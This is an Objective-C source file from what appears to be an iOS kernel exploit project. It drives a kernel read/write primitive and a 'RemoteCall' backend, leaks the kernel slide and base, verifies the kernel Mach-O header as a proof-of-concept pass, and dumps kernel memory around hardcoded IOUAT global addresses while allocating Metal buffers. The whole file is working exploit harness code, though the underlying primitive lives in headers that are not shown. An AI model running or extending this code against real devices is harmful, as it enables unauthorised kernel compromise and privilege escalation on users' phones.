#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>
#import <mach/mach.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <stdio.h>
#import <dispatch/dispatch.h>
#include <sys/sysctl.h>
#import <Metal/Metal.h>

static void DemoLog(NSString* line) {
    NSLog(@"[Demo] %{public}@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}

#pragma mark - ROOT (IOUAT instance probe via KRW)

// IOUAT (IOUnifiedAddressTranslator) drives the four SPTM UAT endpoints.
// Kernel globals read on 27.0.1: 0xfffffff00ad6a510 mode=1, +0x518 state=1,
// +0x520 debug=0, +0x528 = 0xfffffff0... (kernel heap pointer),
// +0x530 = 0 (empty). This probe treats +0x528 as the IOUAT instance
// candidate, dumps its first 0x100 bytes, allocates/frees Metal buffers and
// re-reads to look for unmap activity. Reads only; no kernel writes.

static uint64_t RootReadK64(uint64_t address) {
    uint64_t value = 0;
    if (krw_kreadbuf(address, &value, sizeof(value)) != KRWStatusOK) return 0;
    return value;
}

static void RootEmitHex(void (^emit)(NSString*), NSString* tag, uint64_t address, size_t length) {
    uint8_t bytes[0x40];
    for (size_t off = 0; off < length; off += sizeof(bytes)) {
        size_t chunk = length - off;
        if (chunk > sizeof(bytes)) chunk = sizeof(bytes);
        if (krw_kreadbuf(address + off, bytes, chunk) != KRWStatusOK) {
            emit([NSString stringWithFormat:@"%@+%#zx unreadable at %#llx", tag, off, address + off]);
            return;
        }
        NSMutableString* line = [NSMutableString stringWithFormat:@"%@+%#zx:", tag, off];
        for (size_t i = 0; i < chunk; ++i) {
            [line appendFormat:@"%@%02x", (i % 8 == 0) ? @" " : @"", bytes[i]];
        }
        emit(line);
    }
}

static void RootPeekPointers(void (^emit)(NSString*), NSString* tag, uint64_t address, size_t qwords) {
    for (size_t i = 0; i < qwords; ++i) {
        uint64_t value = RootReadK64(address + i * 8);
        if ((value >> 40) != 0xffffffULL) continue;   // 0xfffffff... kernel VA only
        emit([NSString stringWithFormat:@"%@[%zu] ptr=%#llx", tag, i, value]);
        RootEmitHex(emit, [NSString stringWithFormat:@"%@_%zu", tag, i], value, 0x40);
    }
}

void RootRun(void (^log)(NSString*), void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    void (^emit)(NSString*) = [^(NSString* line) {
        NSLog(@"[Root] %{public}@", line);
        if (log) log(line);
    } copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      emit(@"start: IOUAT instance probe v2 (raw dump, no pointer gate)");
      int status = krw_init(^(NSString* line) { emit(line); });
      if (status != KRWStatusOK) {
          emit([NSString stringWithFormat:@"krw_init failed (%d): %@", status, krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      uint64_t slide = info.kernelSlide;
      uint64_t base = 0xfffffff00ad6a000ULL + slide;
      uint64_t mode = RootReadK64(base + 0x510);
      uint64_t state = RootReadK64(base + 0x518);
      uint64_t debug = RootReadK64(base + 0x520);
      uint64_t s528 = RootReadK64(base + 0x528);
      uint64_t s530 = RootReadK64(base + 0x530);
      emit([NSString stringWithFormat:@"iouat globals base=%#llx mode=%#llx state=%#llx debug=%#llx s528=%#llx s530=%#llx",
            base, mode, state, debug, s528, s530]);
      uint64_t candidate = s530 ? s530 : s528;
      emit([NSString stringWithFormat:@"candidate=%#llx", candidate]);
      // No pointer-validity gate: gLayoutReady is only initialised by the target
      // resolver, so RCDemoKernelPointer() rejects everything here. Just try the
      // read; krw_kreadbuf reports failure as an "unreadable" line.
      if (candidate) {
          RootEmitHex(emit, @"cand", candidate, 0x100);
          RootPeekPointers(emit, @"hop", candidate, 16);
      }
      RootEmitHex(emit, @"glob", base + 0x4e0, 0x90);

      id<MTLDevice> device = MTLCreateSystemDefaultDevice();
      emit([NSString stringWithFormat:@"metal device=%@", device ? device.name : @"(nil)"]);
      if (device) {
          const NSUInteger count = 64, length = 1 << 16;
          NSMutableArray* buffers = [NSMutableArray arrayWithCapacity:count];
          for (NSUInteger i = 0; i < count; ++i) {
              id<MTLBuffer> buffer = [device newBufferWithLength:length options:MTLResourceStorageModeShared];
              if (buffer) [buffers addObject:buffer];
          }
          emit([NSString stringWithFormat:@"allocated %lu buffers (%lu bytes each)", (unsigned long)buffers.count, (unsigned long)length]);
          [buffers removeAllObjects];
          buffers = nil;
          usleep(800 * 1000);
      }
      uint64_t s528b = RootReadK64(base + 0x528);
      uint64_t s530b = RootReadK64(base + 0x530);
      emit([NSString stringWithFormat:@"after metal s528=%#llx s530=%#llx", s528b, s530b]);
      uint64_t candidate2 = s530b ? s530b : s528b;
      if (candidate2) {
          RootEmitHex(emit, @"cand2", candidate2, 0x100);
          RootPeekPointers(emit, @"hop2", candidate2, 16);
      }
      RootEmitHex(emit, @"glob2", base + 0x4e0, 0x90);
      krw_deinit();
      finish(YES);
    });
}
